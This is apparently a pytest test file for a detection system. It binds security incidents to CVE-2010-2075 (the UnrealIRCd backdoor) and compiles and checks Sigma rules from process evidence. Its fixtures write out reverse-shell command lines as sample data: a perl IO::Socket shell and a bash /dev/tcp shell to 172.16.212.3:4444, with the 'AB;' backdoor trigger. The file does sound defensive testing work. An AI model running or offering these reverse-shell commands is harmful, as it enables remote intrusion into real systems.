"""PHASE 1 incident-binding: artifacts, provenance, idiom filtering, core/variant compile, self-verify, and
service-rooted incident selection. Offline sqlite; no network; no model; block_ip code is never touched."""
from __future__ import annotations

from datetime import datetime, timezone

import pytest
from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine
from sqlalchemy.pool import StaticPool

from app.models.base import Base
from app.models.incident import Incident
from app.models.cve_agent import CveCache
from app.schemas.enums import IncidentSeverity, IncidentStatus
from app.services.cve_agent import incident_binding as IB
from app.services.ai import rule_assistant as RA
from app.services.detection import sigma_runtime

# ircd -> sh(/bin/dash) with the UnrealIRCd 'AB;' backdoor marker + perl reverse shell; attacker IP:port present.
WEBSHELL_EV = {
    "process": {"pid": 4149, "parent_pid": 1694, "exe_path": "/bin/dash", "name": "sh",
                "cmdline": "sh -c AB;perl -MIO -e 'IO::Socket::INET(PeerAddr,\"172.16.212.3:4444\")'"},
    "parent": {"pid": 1694, "name": "ircd", "exe_path": "/opt/unrealircd/Unreal3.2/src/ircd"},
}
# The perl reverse shell double-forked, so its recorded parent is init (pid 1): no usable service edge.
REVSHELL_EV = {
    "process": {"pid": 4151, "parent_pid": 1, "exe_path": "/usr/bin/perl", "name": "perl",
                "cmdline": "perl -MIO -e 'IO::Socket::INET(PeerAddr,\"172.16.212.3:4444\")'"},
    "ancestry": [{"pid": 1, "parent_pid": 0, "exe_path": "/sbin/init", "name": "init"}],
}
BENIGN_EV = {
    "process": {"pid": 7897, "parent_pid": 7896, "exe_path": "/bin/dash", "name": "sh",
                "cmdline": "/bin/sh -c /opt/larp-agent/bin/larp-timesync"},
    "parent": {"pid": 7896, "name": "cron", "exe_path": "/usr/sbin/cron"},
}


class _Inc:
    def __init__(self, id, ev):
        self.id = id
        self.detection_evidence = ev


def test_extract_command_idioms_filters_volatile():
    toks, dropped = IB.extract_command_idioms(
        "sh -c AB;bash -c '0<&199-;exec 199<>/dev/tcp/172.16.212.3/4444;sh <&199'")
    assert "AB;" in toks and "/dev/tcp/" in toks
    assert "172.16.212.3" in dropped
    # No token may carry the attacker IP or port.
    assert all("172.16" not in t and "4444" not in t for t in toks)


def test_extract_artifacts_webshell_chain_and_provenance():
    art = IB.extract_artifacts(_Inc("inc1", WEBSHELL_EV))
    assert art["chain"]["parent_name"] == "ircd"
    assert art["chain"]["child_name"] == "sh"
    assert "AB;" in art["command_tokens"] and "IO::Socket" in art["command_tokens"]
    assert "172.16.212.3" in art["dropped_volatile"]
    # Every provenance row traces to a concrete source.
    assert art["provenance"] and all(p.get("source_ref") for p in art["provenance"])
    assert all(p.get("source_type") == "incident_event" for p in art["provenance"])


def test_reverse_shell_reparented_to_init_has_no_service_chain():
    art = IB.extract_artifacts(_Inc("inc2", REVSHELL_EV))
    # init is not a real service edge, so no chain -- but the command idioms are still extracted.
    assert art.get("chain") is None
    assert "IO::Socket" in art["command_tokens"]


def test_build_core_intent_compiles_to_broad_core():
    art = IB.extract_artifacts(_Inc("inc1", WEBSHELL_EV))
    ci = IB.build_core_intent(art, {"platform": "linux", "severity": "high"})
    yaml_text, rule = RA.compile_rule(ci, description="core")
    sel = rule["detection"]["selection"]
    assert sel["ParentImage|endswith"] == ["/ircd"]
    assert any(v.endswith("/sh") or v.endswith("/dash") for v in sel["Image|endswith"])
    assert "CommandLine|contains" not in sel  # core is broad/durable: parent + child only
    assert rule["detection"]["condition"] == "selection"  # engine only runs a single selection


def test_variant_adds_contains_and_falsepositives_distinct_id():
    art = IB.extract_artifacts(_Inc("inc1", WEBSHELL_EV))
    ci = IB.build_core_intent(art, {"platform": "linux", "severity": "high"})
    _, core = RA.compile_rule(ci, description="core")
    fp = IB.falsepositives_for("ircd", "sh")
    _, var = RA.compile_rule(ci, description="variant", command_contains=art["command_tokens"], falsepositives=fp)
    assert "CommandLine|contains" in var["detection"]["selection"]
    assert var["falsepositives"] == fp
    assert var["id"] != core["id"]
    assert "CommandLine|contains" not in core["detection"]["selection"]  # backward-compat: core unchanged


def test_compile_rule_backcompat_no_new_kwargs():
    art = IB.extract_artifacts(_Inc("inc1", WEBSHELL_EV))
    ci = IB.build_core_intent(art, {"platform": "linux", "severity": "high"})
    _, rule = RA.compile_rule(ci, description="x")
    assert "falsepositives" not in rule
    assert "CommandLine|contains" not in rule["detection"]["selection"]


def test_self_verify_matches_own_event_not_benign():
    art = IB.extract_artifacts(_Inc("inc1", WEBSHELL_EV))
    ci = IB.build_core_intent(art, {"platform": "linux", "severity": "high"})
    _, core = RA.compile_rule(ci, description="core")
    own = IB.event_from_artifacts(art)
    assert IB.verify_rule(core, own)["matched"] is True
    benign = sigma_runtime.normalize_event(
        {"exe": "/bin/dash", "name": "sh", "parent_exe": "/usr/sbin/cron", "parent_name": "cron",
         "cmdline": "/bin/sh -c /opt/larp-agent/bin/larp-timesync", "pid": 7897, "parent_pid": 7896})
    assert IB.verify_rule(core, benign)["matched"] is False


def test_render_rationale_has_a_line_per_provenance_row():
    art = IB.extract_artifacts(_Inc("inc1", WEBSHELL_EV))
    text = IB.render_rationale(art["provenance"], bound=True)
    assert text.count("\n") >= len(art["provenance"])  # header + one line each
    assert "inc1" in text


@pytest.fixture
async def sf():
    engine = create_async_engine("sqlite+aiosqlite://", connect_args={"check_same_thread": False},
                                 poolclass=StaticPool)
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)
    yield async_sessionmaker(engine, expire_on_commit=False)
    await engine.dispose()


async def _add_incident(s, iid, ev):
    s.add(Incident(id=iid, title="t", description="d", severity=IncidentSeverity.HIGH,
                   status=IncidentStatus.OPEN, agent_id=None, risk_score=50.0,
                   detection_evidence=ev, created_at=datetime.now(timezone.utc)))


async def test_find_binding_incident_prefers_service_rooted(sf):
    async with sf() as s:
        s.add(CveCache(cve_id="CVE-2010-2075",
                       description="UnrealIRCd 3.2.8.1 contains a Trojan in the DEBUG3_DOLOG_SYSTEM macro",
                       source_url="https://nvd.nist.gov/vuln/detail/CVE-2010-2075", content_hash="h"))
        await _add_incident(s, "inc_benign", BENIGN_EV)
        await _add_incident(s, "inc_ircd", WEBSHELL_EV)
        await s.commit()
    async with sf() as s:
        inc = await IB.find_binding_incident(s, cve_id="CVE-2010-2075", intent={})
    assert inc is not None and inc.id == "inc_ircd"


async def test_find_binding_incident_none_without_service_token(sf):
    async with sf() as s:
        s.add(CveCache(cve_id="CVE-2099-9999",
                       description="The Linux kernel mishandles memory in an unspecified component",
                       source_url="https://nvd.nist.gov/vuln/detail/CVE-2099-9999", content_hash="h"))
        await _add_incident(s, "inc_benign", BENIGN_EV)
        await s.commit()
    async with sf() as s:
        # kernel CVE: no token names a process parent, and the only incident is benign cron -> no binding.
        inc = await IB.find_binding_incident(s, cve_id="CVE-2099-9999", intent={})
        inc2 = await IB.find_binding_incident(s, cve_id=None, intent={})
    assert inc is None and inc2 is None
